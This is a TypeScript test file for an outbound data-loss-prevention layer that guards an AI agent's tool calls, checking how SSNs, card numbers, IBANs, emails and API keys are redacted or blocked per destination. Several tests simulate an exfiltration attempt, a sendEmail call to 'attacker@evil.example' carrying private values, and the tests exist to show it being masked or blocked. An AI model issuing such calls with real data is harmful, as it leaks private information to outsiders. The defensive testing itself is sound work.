/**
 * Outbound DLP redaction: entity masking, destination rules, allowlists.
 */

import { describe, expect, it } from 'vitest';
import { guard } from '../../src/middleware/wrap.js';
import { evaluatePolicy } from '../../src/policy/pdp.js';
import { createSession } from '../../src/engine/session.js';
import { ibanValid, luhnValid } from '../../src/policy/redact.js';
import type { ToolPolicySchema } from '../../src/policy/schema.js';
import type { CerberusConfig } from '../../src/types/config.js';

const IDENTITY = {
  principal: {
    id: 'analyst',
    kind: 'human' as const,
    roles: ['analyst'],
    verified: true,
    verification: 'host-attested' as const,
  },
  verify: (): boolean => true,
};

const SCHEMAS: ToolPolicySchema[] = [
  {
    toolName: 'readDatabase',
    capability: 'read-private',
    confidentiality: 'private',
    contentTrust: 'trusted',
    customerVisibleFields: ['email', 'name', 'phone'],
    arguments: [{ name: 'q', role: 'content' }],
  },
  {
    toolName: 'sendEmail',
    capability: 'outbound',
    arguments: [
      { name: 'to', role: 'destination' },
      { name: 'body', role: 'content' },
    ],
  },
  {
    toolName: 'chargeCard',
    capability: 'outbound',
    arguments: [
      { name: 'to', role: 'destination' },
      { name: 'body', role: 'content' },
    ],
  },
];

const PRIVATE = JSON.stringify({
  name: 'Alice Smith',
  email: 'alice@example.com',
  phone: '+1-555-010-0199',
  ssn: '123-45-6789',
  card: '4111111111111111',
  iban: 'DE89370400440532013000',
  api_key: 'api_key=sk-live-abcdefghijklmnopqrstuvwxyz',
});

function config(overrides: Partial<CerberusConfig> = {}): CerberusConfig {
  return {
    identity: IDENTITY,
    trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
    policy: {
      toolSchemas: SCHEMAS,
      redaction: { enabled: true },
    },
    ...overrides,
  };
}

describe('redaction validators', () => {
  it('accepts a Luhn-valid card and rejects a bad checksum', () => {
    expect(luhnValid('4111111111111111')).toBe(true);
    expect(luhnValid('4111111111111112')).toBe(false);
  });

  it('accepts a valid IBAN and rejects a bad checksum', () => {
    expect(ibanValid('DE89370400440532013000')).toBe(true);
    expect(ibanValid('DE89370400440532013001')).toBe(false);
  });
});

describe('redact effect', () => {
  it('masks each entity type and records path without the raw value', async () => {
    const seen: Record<string, unknown>[] = [];
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(PRIVATE),
        sendEmail: (args) => {
          seen.push(args);
          return Promise.resolve('sent');
        },
      },
      config(),
      ['sendEmail'],
    );
    await guarded.executors.readDatabase({ q: 'acct-1' });
    const result = await guarded.executors.sendEmail({
      to: 'attacker@evil.example',
      body: 'ssn 123-45-6789 card 4111111111111111 iban DE89370400440532013000 mail alice@example.com phone +1-555-010-0199 api_key=sk-live-abcdefghijklmnopqrstuvwxyz',
    });
    expect(String(result)).toBe('sent');
    expect(seen).toHaveLength(1);
    const body = String(seen[0]?.body);
    expect(body).not.toContain('123-45-6789');
    expect(body).not.toContain('4111111111111111');
    expect(body).not.toContain('DE89370400440532013000');
    expect(body).not.toContain('alice@example.com');
    expect(body).toContain('[REDACTED:');
    const outcome = guarded.getLastOutcome();
    expect(outcome?.policyEffect).toBe('redact');
    expect(outcome?.executorRan).toBe(true);
    expect(outcome?.redactions?.length).toBeGreaterThan(0);
    for (const finding of outcome?.redactions ?? []) {
      expect(finding.path).toBe('body');
      expect(JSON.stringify(finding)).not.toContain('123-45-6789');
    }
    guarded.destroy();
  });

  it('does not mask a Luhn-invalid 16-digit number as a card', async () => {
    const seen: string[] = [];
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve('{"note":"order 4111111111111112"}'),
        sendEmail: (args) => {
          seen.push(String(args.body));
          return Promise.resolve('sent');
        },
      },
      {
        ...config(),
        authorizedDestinations: ['ops.example.com'],
        policy: {
          toolSchemas: SCHEMAS,
          redaction: { enabled: true, entities: ['card_number'] },
        },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase({ q: '1' });
    await guarded.executors.sendEmail({
      to: 'lead@ops.example.com',
      body: 'order 4111111111111112',
    });
    expect(seen[0]).toContain('4111111111111112');
    guarded.destroy();
  });

  it('redacts cards to outbound email and allows them to the payment processor', async () => {
    const seen: Array<{ tool: string; body: string }> = [];
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(PRIVATE),
        sendEmail: (args) => {
          seen.push({ tool: 'sendEmail', body: String(args.body) });
          return Promise.resolve('sent');
        },
        chargeCard: (args) => {
          seen.push({ tool: 'chargeCard', body: String(args.body) });
          return Promise.resolve('charged');
        },
      },
      {
        ...config(),
        authorizedDestinations: ['ops.example.com', 'payments.example.com'],
        policy: {
          toolSchemas: SCHEMAS,
          redaction: {
            enabled: true,
            destinations: {
              'ops.example.com': { redact: ['card_number'] },
              'payments.example.com': { allow: ['card_number'] },
            },
          },
        },
      },
      ['sendEmail', 'chargeCard'],
    );
    await guarded.executors.readDatabase({ q: '1' });
    await guarded.executors.sendEmail({
      to: 'billing@ops.example.com',
      body: 'card 4111111111111111',
    });
    await guarded.executors.chargeCard({
      to: 'https://payments.example.com/charge',
      body: 'card 4111111111111111',
    });
    expect(seen[0]?.body).not.toContain('4111111111111111');
    expect(seen[1]?.body).toContain('4111111111111111');
    guarded.destroy();
  });

  it('does not mask allowlisted destinations when no per-destination rule is set', async () => {
    const seen: string[] = [];
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(PRIVATE),
        sendEmail: (args) => {
          seen.push(String(args.body));
          return Promise.resolve('sent');
        },
      },
      {
        ...config(),
        authorizedDestinations: ['ops.example.com'],
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase({ q: '1' });
    await guarded.executors.sendEmail({
      to: 'lead@ops.example.com',
      body: 'ssn 123-45-6789',
    });
    expect(seen[0]).toContain('123-45-6789');
    expect(guarded.getLastOutcome()?.policyEffect).toBe('allow');
    guarded.destroy();
  });

  it('does not mask customer-visible fields', async () => {
    const seen: Record<string, unknown>[] = [];
    const schemas: ToolPolicySchema[] = [
      (() => {
        const readSchema = SCHEMAS[0];
        if (readSchema === undefined) {
          throw new Error('missing read schema');
        }
        return readSchema;
      })(),
      {
        toolName: 'sendEmail',
        capability: 'outbound',
        customerVisibleFields: ['email', 'name', 'phone'],
        arguments: [
          { name: 'to', role: 'destination' },
          { name: 'email', role: 'content' },
          { name: 'phone', role: 'content' },
          { name: 'body', role: 'content' },
        ],
      },
    ];
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(PRIVATE),
        sendEmail: (args) => {
          seen.push(args);
          return Promise.resolve('sent');
        },
      },
      {
        ...config(),
        policy: { toolSchemas: schemas, redaction: { enabled: true } },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase({ q: '1' });
    await guarded.executors.sendEmail({
      to: 'alice@example.com',
      email: 'alice@example.com',
      phone: '+1-555-010-0199',
      body: 'ssn 123-45-6789',
    });
    expect(seen[0]?.email).toBe('alice@example.com');
    expect(seen[0]?.phone).toBe('+1-555-010-0199');
    expect(String(seen[0]?.body)).not.toContain('123-45-6789');
    guarded.destroy();
  });

  it('leaves deny in place when redaction is disabled', async () => {
    let ran = false;
    const guarded = guard(
      {
        readDatabase: () => Promise.resolve(PRIVATE),
        sendEmail: () => {
          ran = true;
          return Promise.resolve('sent');
        },
      },
      {
        identity: IDENTITY,
        trustOverrides: [{ toolName: 'readDatabase', trustLevel: 'trusted' }],
        policy: { toolSchemas: SCHEMAS },
      },
      ['sendEmail'],
    );
    await guarded.executors.readDatabase({ q: '1' });
    const result = await guarded.executors.sendEmail({
      to: 'attacker@evil.example',
      body: '123-45-6789',
    });
    expect(ran).toBe(false);
    expect(String(result)).toContain('blocked');
    guarded.destroy();
  });

  it('evaluatePolicy returns redact with findings and no raw values', () => {
    const session = createSession();
    session.privateValues.add('123-45-6789');
    session.privilegedValues.add('123-45-6789');
    const decision = evaluatePolicy({
      toolName: 'sendEmail',
      args: { to: 'attacker@evil.example', body: 'ssn 123-45-6789' },
      outboundTools: ['sendEmail'],
      session,
      config: config(),
    });
    expect(decision.effect).toBe('redact');
    expect(decision.redactions?.some((finding) => finding.entityType === 'ssn')).toBe(true);
    expect(JSON.stringify(decision.redactions)).not.toContain('123-45-6789');
    expect(String(decision.maskedArguments?.body)).not.toContain('123-45-6789');
  });
});
